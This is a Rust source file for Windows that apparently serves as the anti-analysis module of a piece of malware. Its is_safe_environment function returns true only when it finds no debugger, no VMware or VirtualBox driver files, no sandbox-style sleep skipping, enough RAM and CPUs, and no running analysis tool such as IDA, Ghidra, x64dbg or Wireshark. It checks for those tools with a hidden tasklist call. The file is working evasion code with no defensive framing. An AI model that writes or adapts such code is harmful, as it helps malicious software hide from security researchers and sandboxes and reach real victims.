use windows_sys::Win32::System::Diagnostics::Debug::*;
use windows_sys::Win32::System::SystemInformation::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::Foundation::*;

pub fn is_safe_environment() -> bool {
    !debugger_present()
        && !vm_detected()
        && !sandbox_timing()
        && !low_resources()
        && !analysis_procs()
}

fn debugger_present() -> bool {
    unsafe {
        if IsDebuggerPresent() != 0 {
            return true;
        }
        let mut remote: BOOL = 0;
        CheckRemoteDebuggerPresent(GetCurrentProcess(), &mut remote);
        remote != 0
    }
}

fn vm_detected() -> bool {
    let markers = [
        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
        "C:\\Windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\Windows\\System32\\drivers\\VBoxMouse.sys",
        "C:\\Windows\\System32\\drivers\\VBoxGuest.sys",
    ];
    markers.iter().any(|p| std::path::Path::new(p).exists())
}

fn sandbox_timing() -> bool {
    let start = std::time::Instant::now();
    unsafe {
        Sleep(1500);
    }
    start.elapsed().as_millis() < 1300
}

fn low_resources() -> bool {
    unsafe {
        let mut ms: MEMORYSTATUSEX = std::mem::zeroed();
        ms.dwLength = std::mem::size_of::<MEMORYSTATUSEX>() as u32;
        GlobalMemoryStatusEx(&mut ms);
        if ms.ullTotalPhys < 2_000_000_000 {
            return true;
        }
        let mut si: SYSTEM_INFO = std::mem::zeroed();
        GetSystemInfo(&mut si);
        si.dwNumberOfProcessors < 2
    }
}

fn analysis_procs() -> bool {
    let bad = [
        "x64dbg.exe", "x32dbg.exe", "ollydbg.exe", "ida64.exe",
        "processhacker.exe", "procmon.exe", "procexp.exe",
        "wireshark.exe", "fiddler.exe", "dnspy.exe", "ghidra.exe",
    ];
    if let Some(output) =
        crate::utils::win32::run_hidden("tasklist", &["/FO", "CSV", "/NH"])
    {
        let lower = output.to_lowercase();
        return bad.iter().any(|b| lower.contains(b));
    }
    false
}
